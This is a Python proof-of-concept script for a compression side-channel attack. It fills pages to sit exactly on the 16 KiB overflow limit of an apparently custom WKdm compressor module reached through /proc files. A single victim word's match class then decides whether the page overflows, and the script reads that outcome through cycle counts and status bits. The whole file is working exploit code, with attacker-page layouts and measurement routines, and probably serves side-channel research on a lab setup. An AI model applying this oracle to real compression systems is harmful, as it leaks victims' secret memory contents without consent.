#!/usr/bin/env python3
"""
Construct attacker pages that sit right on the wkdm overflow threshold, so
a single victim word's tag class tips the entire page between "fits" and
"overflows" — a ~1700-cycle side-channel oracle.

Packet bit costs (including amortized 2-bit tag per word from the group-
of-4 command byte):
    ZERO = 2, EXACT = 6, PARTIAL = 16, MISS = 34

Overflow trigger:  packed_bits > 131072  (16 KiB * 8)

Two baseline setups:
    EXACT-oracle:   3640 MISS + 454 PARTIAL  = 131058 attacker-bits
                    victim EXACT (+6)    -> 131064   no overflow
                    victim PARTIAL (+16) -> 131074   OVERFLOW
                    victim MISS (+34)    -> 131092   OVERFLOW
    HIGH23-oracle:  3639 MISS + 456 PARTIAL  = 131056 attacker-bits
                    victim EXACT (+6)    -> 131062   no overflow
                    victim PARTIAL (+16) -> 131072   no overflow (at limit)
                    victim MISS (+34)    -> 131090   OVERFLOW
"""

import os
import struct
import sys
import argparse
from itertools import combinations

PAGE_WORDS = 4096
PAGE_BYTES = 16384

WKDMC    = "/proc/wkdmc"
CYCLES_C = "/proc/wkdmc_cycles"
D_STATUS = "/proc/wkdmd_status"
ITERS    = "/proc/wkdmc_bench_iters"


def xor_slot(hi8):
    return ((hi8 >> 4) ^ hi8) & 0xF


HI8_BY_SLOT = {s: [h for h in range(256) if xor_slot(h) == s]
               for s in range(16)}


def mk_word(top14, hi8, low10):
    return ((top14 & 0x3FFF) << 18) | ((hi8 & 0xFF) << 10) | (low10 & 0x3FF)


def set_iters(n):
    with open(ITERS, "wb") as f:
        f.write(struct.pack("<I", n))


def push_and_measure(page_bytes):
    with open(WKDMC, "wb") as f:
        f.write(page_bytes)
    with open(CYCLES_C, "rb") as f:
        raw = f.read()
    (n,) = struct.unpack_from("<I", raw, 0)
    samples = struct.unpack_from("<%dQ" % n, raw, 4)
    min_cy = min(samples)
    with open(D_STATUS, "rb") as f:
        status, mism, _ = struct.unpack("<QII", f.read(16))
    return min_cy, status, mism


def build_page(num_miss_slot1, num_partial_slot0, victim_word, victim_idx,
               prime_slot0_top14=0x1, prime_slot0_hi8_slot0=0x00):
    """Build a 4096-word page with:
      - 1 priming MISS on slot 0 at word 0
      - num_partial_slot0 PARTIALs on slot 0 at words 1..num_partial_slot0
      - num_miss_slot1 MISSes on slot 1 at words after
      - victim_word at word `victim_idx`
    Remaining slots padded with ZERO (value 0).
    Raises ValueError if the requested structure doesn't fit.
    """
    if num_partial_slot0 + num_miss_slot1 + 2 > PAGE_WORDS:
        raise ValueError("too many words")

    words = [0] * PAGE_WORDS

    # Word 0: prime slot 0
    hi8_s0 = HI8_BY_SLOT[0][0]  # 0x00
    assert xor_slot(hi8_s0) == 0
    prime_s0 = mk_word(prime_slot0_top14, hi8_s0, 0)
    words[0] = prime_s0

    # Words 1..num_partial_slot0: PARTIAL on slot 0 (same high22 as prime, varying low9)
    # Low10 must differ from previous to stay PARTIAL (else EXACT).
    for i in range(num_partial_slot0):
        # cycle through low10 values 1..num_partial+1, skip 0 which might be taken
        low10 = ((i + 1) % 0x3FF) + 1
        words[1 + i] = mk_word(prime_slot0_top14, hi8_s0, low10)

    # Next: num_miss_slot1 distinct-high22 MISSes on slot 1.
    # For slot 1: xor_slot(hi8) == 1. E.g. hi8=0x01 (0^1=1).
    hi8_s1 = HI8_BY_SLOT[1][0]  # first slot-1 hi8
    assert xor_slot(hi8_s1) == 1
    start = 1 + num_partial_slot0
    # Need distinct top14 values. Use iota starting at some base.
    for i in range(num_miss_slot1):
        top14 = (i + 1) & 0x3FFF
        if top14 == 0:
            top14 = 1  # avoid zero word
        words[start + i] = mk_word(top14, hi8_s1, 0)

    # Place victim
    words[victim_idx] = victim_word

    # Remaining positions are zero-padded already.
    return struct.pack("<%dI" % PAGE_WORDS, *words)


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--mode", choices=["exact", "high23"], default="exact",
                   help="exact-oracle (EXACT fits, PARTIAL/MISS overflow) or "
                        "high23-oracle (EXACT/PARTIAL fit, MISS overflows)")
    p.add_argument("--bench-iters", type=int, default=4096)
    args = p.parse_args()

    set_iters(args.bench_iters)

    if args.mode == "exact":
        num_miss_s1, num_partial_s0 = 3640, 454
    else:
        num_miss_s1, num_partial_s0 = 3639, 456

    # Pick V_guess: on slot 5 (just an arbitrary slot not used by our padding).
    # V_guess is what attacker will prime dict[slot_5] with. We'll prime it
    # by placing V_guess itself as the LAST word of the attacker region,
    # right before the victim slot. Then the victim slot comes after.
    # Simpler: prime V_guess at a word position AFTER the padding MISSes,
    # then place victim at the next (last) word.

    # Layout plan:
    #   word 0                : prime slot 0 (MISS, high22=H0)
    #   words 1..454          : PARTIAL on slot 0   (num_partial_s0 of them)
    #   words 455..4094       : MISS on slot 1       (num_miss_s1 of them)
    #                           -- so far: 1 + 454 + 3640 = 4095 attacker slots
    #   word 4095             : VICTIM slot
    #
    # PROBLEM: we haven't primed any slot for the victim! The victim word
    # will classify against the CURRENT dict state at its slot. If victim
    # hashes to slot 0, dict[0] = last PARTIAL on slot 0 -> high23 fixed.
    # If victim hashes to slot 1, dict[1] = last MISS on slot 1.
    # For the victim to hit EXACT/PARTIAL/MISS based on the attacker's
    # guess, we need the dict at victim.slot to equal V_guess at the moment
    # the victim is processed.
    #
    # For a clean experiment, pick victim slot = 1 (our MISS chain slot),
    # and make the LAST MISS exactly V_guess. Then victim classifies against
    # V_guess.

    # Attacker "guess" value, placed as the final MISS in the slot-1 chain.
    V_guess = mk_word(top14=0x1234, hi8=HI8_BY_SLOT[1][0], low10=0x123)
    # xor_slot(hi8)=1 confirmed above.

    # Replace the last slot-1 MISS with V_guess so dict[1] = V_guess at the
    # moment the victim word is processed.
    # We'll reconstruct the page manually to control this precisely.
    words = [0] * PAGE_WORDS
    hi8_s0 = HI8_BY_SLOT[0][0]
    hi8_s1 = HI8_BY_SLOT[1][0]

    # Word 0: slot-0 prime
    words[0] = mk_word(0x0001, hi8_s0, 0)

    # Words 1..num_partial_s0: PARTIAL on slot 0
    for i in range(num_partial_s0):
        low10 = ((i + 1) % 0x3FE) + 1  # non-zero, distinct from prev
        words[1 + i] = mk_word(0x0001, hi8_s0, low10)

    # Words after: MISS on slot 1, all distinct high22, with the LAST one = V_guess
    miss_start = 1 + num_partial_s0
    for i in range(num_miss_s1 - 1):
        top14 = (i + 2) & 0x3FFF  # avoid V_guess's top14 = 0x1234
        if top14 == 0 or top14 == 0x1234:
            top14 = (top14 + 1) & 0x3FFF
        words[miss_start + i] = mk_word(top14, hi8_s1, 0)
    # Last MISS = V_guess
    words[miss_start + num_miss_s1 - 1] = V_guess

    # Last word: victim
    victim_idx = miss_start + num_miss_s1
    assert victim_idx == PAGE_WORDS - 1, f"victim_idx={victim_idx}"

    def run(victim_word, label):
        words[victim_idx] = victim_word
        page = struct.pack("<%dI" % PAGE_WORDS, *words)
        cy, status, mism = push_and_measure(page)
        with open(WKDMC, "rb") as f:
            csize = len(f.read())
        overflow = (status & 0x2000) != 0
        tag = "OVERFLOW" if overflow else "fits"
        print(f"  {label:<30s} cy={cy:5d}  csize={csize:5d}  "
              f"status=0x{status:016x}  mism={mism}  {tag}")
        return cy, overflow, csize

    print(f"mode={args.mode}  num_miss_slot1={num_miss_s1}  "
          f"num_partial_slot0={num_partial_s0}  bench_iters={args.bench_iters}")
    print(f"V_guess=0x{V_guess:08x}  high23=0x{V_guess >> 9:07x}  "
          f"low9=0x{V_guess & 0x1FF:03x}")
    print()

    # Test 1: victim = V_guess (EXACT)
    run(V_guess, "victim = V_guess (EXACT)")

    # Test 2: victim = V_guess with low9 flipped (PARTIAL, same high23)
    v_partial = V_guess ^ 0x001
    run(v_partial, "victim = V_guess^1 (PARTIAL)")

    # Test 3: victim with different high23, same slot (MISS)
    v_miss_same_slot = mk_word(0x5678, hi8_s1, 0x111)
    run(v_miss_same_slot, "victim different high23 (MISS)")

    # Test 4: victim = zero (ZERO, shouldn't overflow because 0 < anything)
    run(0, "victim = 0 (ZERO)")


if __name__ == "__main__":
    main()
